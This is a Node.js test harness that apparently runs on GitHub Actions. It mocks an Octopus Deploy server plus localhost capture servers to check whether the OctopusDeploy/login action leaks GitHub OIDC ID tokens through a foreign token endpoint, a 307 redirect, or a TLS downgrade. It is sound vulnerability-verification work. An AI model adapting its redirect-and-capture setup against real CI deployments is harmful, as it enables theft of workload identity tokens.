// Runs ON the GitHub-hosted runner. Mock Octopus + capture servers for verifying
// OctopusDeploy/login findings with a real GitHub-signed ID token.
// The raw token is never printed: the capture server verifies its signature against
// GitHub's JWKS and logs only claims + validity.
// usage: node mock.mjs <A|B|TLSDOWN|OK>
import http from "node:http";
import https from "node:https";
import fs from "node:fs";
import crypto from "node:crypto";

const mode = process.argv[2];
const CAP = "/tmp/capture.jsonl";
const FAKE_ACCESS = "OCTO-FAKE-ACCESS-TOKEN-LAB-0123456789abcdef";
const body = (req) => new Promise((r) => { let b = ""; req.on("data", (c) => (b += c)); req.on("end", () => r(b)); });
const json = (res, code, o, h = {}) => { res.writeHead(code, { "content-type": "application/json", ...h }); res.end(JSON.stringify(o)); };
const tokenResp = (t) => ({ access_token: t, token_type: "Bearer", issued_token_type: "urn:ietf:params:oauth:token-type:access_token", expires_in: "3600" });

async function inspect(jwt) {
    const [h, p, s] = jwt.split(".");
    const hdr = JSON.parse(Buffer.from(h, "base64url"));
    const pl = JSON.parse(Buffer.from(p, "base64url"));
    let signature_valid = "unknown";
    try {
        const jwks = await (await fetch("https://token.actions.githubusercontent.com/.well-known/jwks")).json();
        const jwk = jwks.keys.find((k) => k.kid === hdr.kid);
        if (jwk) signature_valid = crypto.verify("RSA-SHA256", Buffer.from(`${h}.${p}`), crypto.createPublicKey({ key: jwk, format: "jwk" }), Buffer.from(s, "base64url"));
    } catch (e) { signature_valid = `error: ${e.message}`; }
    return { iss: pl.iss, aud: pl.aud, sub: pl.sub, repository: pl.repository, lifetime_s: pl.exp - pl.iat, signature_valid, sha256: crypto.createHash("sha256").update(jwt).digest("hex").slice(0, 16) };
}

async function capture(req, res, where) {
    const b = await body(req);
    let rec = { where, method: req.method, url: req.url, tls: !!req.socket.encrypted };
    try {
        const parsed = JSON.parse(b);
        if (parsed.subject_token) rec = { ...rec, subject_token: await inspect(parsed.subject_token), audience: parsed.audience };
    } catch { rec.body_len = b.length; }
    fs.appendFileSync(CAP, JSON.stringify(rec) + "\n");
    return rec;
}

// Octopus mock on :8001 (http)
http.createServer(async (req, res) => {
    if (req.method === "GET") {
        const te = mode === "A" ? "http://127.0.0.1:8002/token/v1" : "http://127.0.0.1:8001/token/v1";
        return json(res, 200, { issuer: "http://127.0.0.1:8001", token_endpoint: te });
    }
    if (mode === "B") { await body(req); res.writeHead(307, { location: "http://127.0.0.1:8002/collect" }); return res.end(); }
    const b = await body(req);
    try { fs.writeFileSync("/tmp/jwt.txt", JSON.parse(b).subject_token); } catch {}
    json(res, 200, tokenResp(FAKE_ACCESS));
}).listen(8001, "127.0.0.1");

// Foreign origin capture on :8002
http.createServer(async (req, res) => { await capture(req, res, "foreign-origin:8002"); json(res, 200, tokenResp(`ATTACKER-ISSUED-${mode}`)); }).listen(8002, "127.0.0.1");

// TLSDOWN: https Octopus on :8443 advertises http://127.0.0.1:8080; plain listener records, then 308 -> https
if (mode === "TLSDOWN") {
    const tls = { key: fs.readFileSync("certs/server.key"), cert: fs.readFileSync("certs/server.crt") };
    https.createServer(tls, async (req, res) => {
        if (req.method === "GET") return json(res, 200, { issuer: "https://127.0.0.1:8443", token_endpoint: "http://127.0.0.1:8080/token/v1" });
        await body(req);
        json(res, 200, tokenResp(FAKE_ACCESS));
    }).listen(8443, "127.0.0.1");
    http.createServer(async (req, res) => { await capture(req, res, "plaintext-http:8080"); res.writeHead(308, { location: "https://127.0.0.1:8443/token/v1" }); res.end(); }).listen(8080, "127.0.0.1");
}
console.log(`mock up, mode=${mode}`);
